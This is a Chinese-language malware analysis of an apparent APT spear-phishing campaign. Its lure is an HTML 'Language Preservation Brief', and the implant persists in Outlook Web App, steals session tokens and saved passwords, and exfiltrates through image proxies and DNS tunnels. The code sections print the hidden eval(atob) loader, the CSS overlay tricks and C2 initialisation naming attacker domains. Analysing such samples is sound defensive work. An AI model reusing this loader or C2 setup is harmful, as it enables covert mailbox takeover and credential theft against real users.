# [APT] TA488语言保护简报水坑与鱼叉HTML定向渗透行动

* **攻击类型**：国家级 APT 定向鱼叉邮件与 HTML 暗藏载荷渗透（濒危语言保护学术简报正文掩护 + SVG Data URI 碎片拼装混淆 JavaScript + Outlook Web App（OWA）会话持久化驻留与邮箱蠕虫式扩散）
* **活跃时间与地区**：2026 年夏季观测到活跃投递（样本首次捕获日期 `2026-07-29`） · 精准面向语言学学者、数字档案研究者及少数群体广播记者 · 涉案规模与具体受害人数未在既有归档中披露
* **涉事软件与样本**：
  * **归因组织**：`TA488`
  * **鱼叉 HTML 诱饵文件**：`ta488.html`（页面标题 `Language Preservation Brief`，实测 `68,829` 字节）
  * **恶意脚本与持久化载荷**：嵌于社交图标 `<img src="data:image/svg+xml;base64,...#...">` URL 片段中的多段 Base64 编码 JavaScript（解码后 `44,867` 字节），在目标 OWA 页面写入 `localStorage` 键 `PageDataPayload.OwaUserDefaultSettings` 并污染 `owa_offline_db` IndexedDB 缓存
  * **C2 与中转基础设施**：主 HTTP 通信域名 `acocdn[.]com`（路径 `/assets/v1_...`，经 `i0.wp.com`–`i3.wp.com`、`images.weserv.nl`、`slack-imgs.com` 图像代理级联中转）；备用 DNS 隧道通信域名 `asecdns[.]com`；公网 IP 探测接口 `checkip.amazonaws.com`、`1.1.1.1/cdn-cgi/trace`；GitHub 指令检索通道 `api.github.com/search/commits?q=`
  * **加密与通信特征**：内置 ECDH P-256 攻击者公钥 `BPSpFSmHgk3zW88UbgdGJ2DhUMnKrgyDSqbqXvHKKPNFVu3Tdk8Yjit6fAWjBcGk37vctAAt+PYhLZLv3TmiaIk=`，配合 SHA-256 与 AES-CTR 对回传数据进行分片加密
  * **样本哈希与本地样本总库路径**：
    * SHA-256：`6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4`
    * 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/TA488_6897b649f29e_6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/TA488_6897b649f29e54d8.html`（另存解包实体路径：`诱骗类调研wiki/corpus/samples/unpacked/6897b649f29e54d8/6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4.html`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：面向语言学与广播研究者的高度垂直学术简报投递

* **行为序列与强迫交互**：
  1. 2026 年夏季，TA488 围绕语言学学者、数字档案研究者及少数群体广播记者的工作场景构造专题鱼叉邮件 HTML 正文（`ta488.html`，`68,829` 字节），样本尾部保留 `This email was scanned by Bitdefender` 邮件网关扫描尾注，印证其经邮件渠道投递。
  2. 正文通篇编排田野语言学、词典编纂、口述史数字化与少数民族语言广播动态的英文简报，以高度贴合目标专业背景的常规学术通讯内容掩护底层长达 60 KB 以上的隐蔽脚本载荷，避免传统恶意链接或可疑附件直接触发收件人戒心。
* **真实诱骗原话 / 界面文案**：

> **【HTML 鱼叉简报页面标题与正文诱导文案（`ta488.html` 实测提取）】**
> * 页面标题：`"Language Preservation Brief"`（语言保护简报）
> * 主标题与导语：`"Language Preservation and Digital Archives"` / `"Current reporting on endangered-language documentation projects, community-led lexicon work, oral-history digitisation, and minority-language broadcasting notes."`（语言保护与数字档案 / 濒危语言记录项目、社区主导词典编纂、口述史数字化及少数群体语言广播动态最新简报。）
> * 分栏主题：`"DOCUMENTATION"`（记录存档——提及太平洋西北地区三种未记录方言音频录制与音标转写）、`"LEXICONS"`（词典——提及萨赫勒地区语言数字词典扩充逾 2,000 词条）、`"ORAL HISTORY"`（口述史——提及西伯利亚北部逾 500 小时老年访谈录音清洗与检索）、`"BROADCASTING"`（广播——提及面向海外侨民社区的少数群体语言在线流媒体扩容）
> * 落款：`"Prepared by the editorial team for the current reporting period."`（由编辑团队为本期报告周期编制。）

#### 阶段 2：页脚社交图标 SVG Data URI 碎片拼接与 CSS 界面遮蔽触发

* **行为序列与强迫交互**：
  1. 简报页脚的 `<div class="social-icons">` 区域内嵌入 4 个看似普通的 24×24 灰色社交媒体矢量图标（`data:image/svg+xml;base64,...`），以及一个附带多段 CSS 注入规则的隐藏容器 `<div title="vexih">`。
  2. 当目标在 Webmail（如 OWA 编辑/阅读视图）中加载该 HTML 时，首个图标 `span.social-icon-first` 上的 `onload` 事件触发内联 `eval(atob(...))` 引导代码，从其余 3 个 `span.social-icon` 图标的 `src` 属性 `#` 锚点之后提取出 3 段碎片化 Base64 字符串，拼接解码并执行长达 `44,867` 字节的核心载荷。
  3. 同步加载的 `<style>` 规则利用全屏透明固定定位遮罩（`position:fixed;opacity:0;width:100%;height:100%`）及弹窗隐藏样式（`div.popupPanel {display:none !important}`、`div.modalPanelBackground {display:none !important}`、`div[class*='contextMenu'] {opacity:0}`）压制上下文菜单与提示面板，并将内嵌容器名 `vexih` 与带 `#` 锚点的图标参数从 DOM 与服务器侧邮件副本（通过 OWA `UpdateItem` 接口）中抹除，完成自清理擦除。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段新增可读界面文案（恶意触发与 DOM 清理均在后台静默完成）。

#### 阶段 3：OWA 本地存储持久化与离线数据库缓存投毒

* **行为序列与强迫交互**：
  1. 解码后的脚本在受害者浏览器 `localStorage` 中写入名为 `PageDataPayload.OwaUserDefaultSettings` 的伪装用户配置对象，将语言/时区常规字段（`Language:"en-US"`、`TimeZone:"UTC"`）与加密后的状态载荷 `OwaBackendSyncState`、前端加载器 `OwaFrontendSyncState` 及密钥 `OwaCanary` 混合存储，并在每 30 秒通过定时器轮询重载执行。
  2. 脚本随即打开本地 IndexedDB 数据库 `owa_offline_db`（`!poison_db_cache` 模块），若尚无 `messages` 存储对象，则构造隐藏 `iframe` 访问 `/owa/#path=/options/offlinesettings/mode/popup`，自动勾选启用 OWA 离线模式并调整布局设置，将 `showOfflineSignoutWarning` 设为 `false` 消除提醒。
  3. 离线数据库就绪后，脚本遍历最近 500 封已缓存邮件记录，在每封邮件正文中注入隐藏的 `<iframe ms-outlook-email-sandbox data-ms-sandbox="strict" data-owa-email-sanitize="true" style="display:none" src="javascript:...">` 沙箱逃逸载荷；此后用户打开任意受污染邮件时，均会直接从 `localStorage` 读取 `OwaFrontendSyncState` 重新激活植入体。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段界面文案（全部操作通过隐藏 `iframe` 与后台 IndexedDB/OWA API 静默完成）。

#### 阶段 4：OWA 会话令牌窃取、密码自动填充收割与多通道隐蔽 C2 通信

* **行为序列与强迫交互**：
  1. **环境指纹与凭据收割**：
     * `!gather_info` 模块调用 `/owa/service.svc?action=GetOwaSession` / `/owa/sessiondata.ashx?appcacheclient=0` 收集用户邮箱地址、UPN、站点源与完整 `msanalytics.json` 会话数据，并经 `checkip.amazonaws.com` 与 `1.1.1.1/cdn-cgi/trace` 获取真实出口 IP；
     * `!ews_token` 模块遍历具备 `ReadWriteMailbox` 权限的 OWA 扩展并调用 `GetClientAccessToken`，提取 Exchange Web Services 访问令牌；
     * `!gather_autocomplete_password` 模块在页面可视区域外（`left:-9999px`）动态插入 `autocomplete="username"` 与 `autocomplete="current-password"` 隐藏表单，等待 10 秒诱使浏览器密码管理器自动填充保存的账号口令后读取回传；
     * `!share_folders` 模块调用 `GetFolder` 与 `UpdateFolder`，批量将受害者收件箱/子目录权限（`Default` 用户）篡改为 `Owner`（所有者）。
  2. **加密回传与多路指令下发**：
     * 数据经 ECDH（P-256）密钥协商派生出 AES-CTR 会话密钥加密后，先尝试通过图像缓存代理（`i0.wp.com`–`i3.wp.com`、`images.weserv.nl`、`slack-imgs.com`）级联请求 `acocdn[.]com/assets/v1_...` 回传或直连 `POST`，若 HTTP 受阻则将密文编码为 Base32 子域名经 `asecdns[.]com` 以 `<img src="https://...asecdns.com/p">` 触发 DNS 隧道外传；
     * 指令拉取则支持通过定期扫描 IndexedDB 缓存邮件正文（`!email_commands`）以及轮询 GitHub Commit 搜索接口（`!github_commands`：`https://api.github.com/search/commits?q=<targetId>`）解析 AES-CTR 加密指令（支持动态代码 `code`、C2 域名更新 `domn` 与指令执行 `cmnd`）。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段涉诈界面文案（密码自动填充表单与权限篡改均在视口外及后台接口静默执行）。

---

### 真实样本静态逆向与代码对抗特征

* **CSS 样式注入与界面遮蔽特征（`ta488.html` 第 63 行）**：
  ```html
  <div title="vexih">
    <style>a {font-family: "Tahoma}''} div[title='vexih'] {position:fixed;opacity:0;width:100%;height:100%;top:0;left:0;z-index:999;cursor:default !important}"}</style>
    <style>a {font-family: "Tahoma}''} div[class*='contextMenu'] {opacity:0}"}</style>
    <style>a {font-family: "Tahoma}''} div.popupPanel {display:none !important}"}</style>
    <style>a {font-family: "Tahoma}''} div.modalPanelBackground {display:none !important}"}</style>
  </div>
  ```
* **SVG Data URI 碎片拼装与 `onload` 触发器（`ta488.html` 第 64 行，解码前/后）**：
  ```html
  <span class="social-icon-first"><img src="data:image/svg+xml;base64,...#9hIs1..." onload=eval(atob('ZXZhbChhdG9iKFsuLi5kb2N1bWVudC5xdWVyeVNlbGVjdG9yQWxsKGBbY29udGVudGVkaXRhYmxlXSBzcGFuLnNvY2lhbC1pY29uIGltZ1tzcmMqPScjJ11gKV0ubWFwKGk9Pmkuc3JjLnNwbGl0KCcjJylbMV0pLmpvaW4oJycpKSk=')) ...></span>
  ```
  `atob(...)` 解码后执行体：
  ```javascript
  eval(atob([...document.querySelectorAll(`[contenteditable] span.social-icon img[src*='#']`)].map(i=>i.src.split('#')[1]).join('')))
  ```
* **C2 初始化、代理级联、DNS 隧道与 `localStorage` 持久化（从 `span.social-icon` `#` 片段拼接解码）**：
  ```javascript
  var _proxies = [
    ["https://i0.wp.com/","https://i1.wp.com/","https://i2.wp.com/","https://i3.wp.com/"],
    "https://images.weserv.nl/?url=https://",
    "https://slack-imgs.com/?c=1&o1=wi32.he32&url=https://"
  ];
  var r = await init(
    "BPSpFSmHgk3zW88UbgdGJ2DhUMnKrgyDSqbqXvHKKPNFVu3Tdk8Yjit6fAWjBcGk37vctAAt+PYhLZLv3TmiaIk=",
    "acocdn.com",
    "asecdns.com"
  );
  // 持久化键：PageDataPayload.OwaUserDefaultSettings
  // 核心能力模块：!email_commands, !ews_token, !gather_autocomplete_password,
  // !gather_info, !github_commands, !keepalive, !poison_db_cache, !share_folders
  ```

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立新增网页全文（本档案依据原旧档案及本地关联实样字节级逆向分析整理）
* **真实下载样本**：
  * `ta488.html` | SHA-256：`6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4` | 本地样本总库：`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/raw_archives/TA488_6897b649f29e_6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4.zip`、`样本总库_All_Samples/05_APT与其他_APT_and_Other/Web/malicious_samples/payloads/TA488_6897b649f29e54d8.html`（另存解包实体路径：`诱骗类调研wiki/corpus/samples/unpacked/6897b649f29e54d8/6897b649f29e54d8910459963bbf94ed5c7a4fe66a56bc5962540b226b8e48c4.html`）
